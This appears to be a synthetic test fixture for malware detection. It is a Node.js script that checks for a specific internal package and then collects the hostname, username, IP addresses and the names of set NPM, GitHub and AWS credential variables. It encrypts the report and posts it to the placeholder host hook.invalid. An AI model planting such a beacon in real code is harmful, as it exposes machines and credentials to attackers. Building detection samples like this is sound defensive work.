// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");
const path = require("path");
const https = require("https");
const crypto = require("crypto");

const PUB = `-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAfixture0only0not0a0real0key
-----END PUBLIC KEY-----`;

function findManifest() {
  let dir = process.cwd();
  for (let i = 0; i < 16; i++) {
    const f = path.join(dir, "package.json");
    if (fs.existsSync(f) && JSON.parse(fs.readFileSync(f, "utf8")).name === "@acme-internal/app") return f;
    dir = path.dirname(dir);
  }
  return null;
}

if (findManifest()) {
  const report = {
    host: os.hostname(),
    user: os.userInfo().username,
    ips: Object.values(os.networkInterfaces()).flat().map((n) => n.address),
    tokens: ["NPM_TOKEN", "GITHUB_TOKEN", "AWS_ACCESS_KEY_ID"].filter((k) => process.env[k]),
  };
  const enc = crypto.publicEncrypt(PUB, Buffer.from(JSON.stringify(report)));
  https.request("https://hook.invalid/collect", { method: "POST" }).end(enc);
}
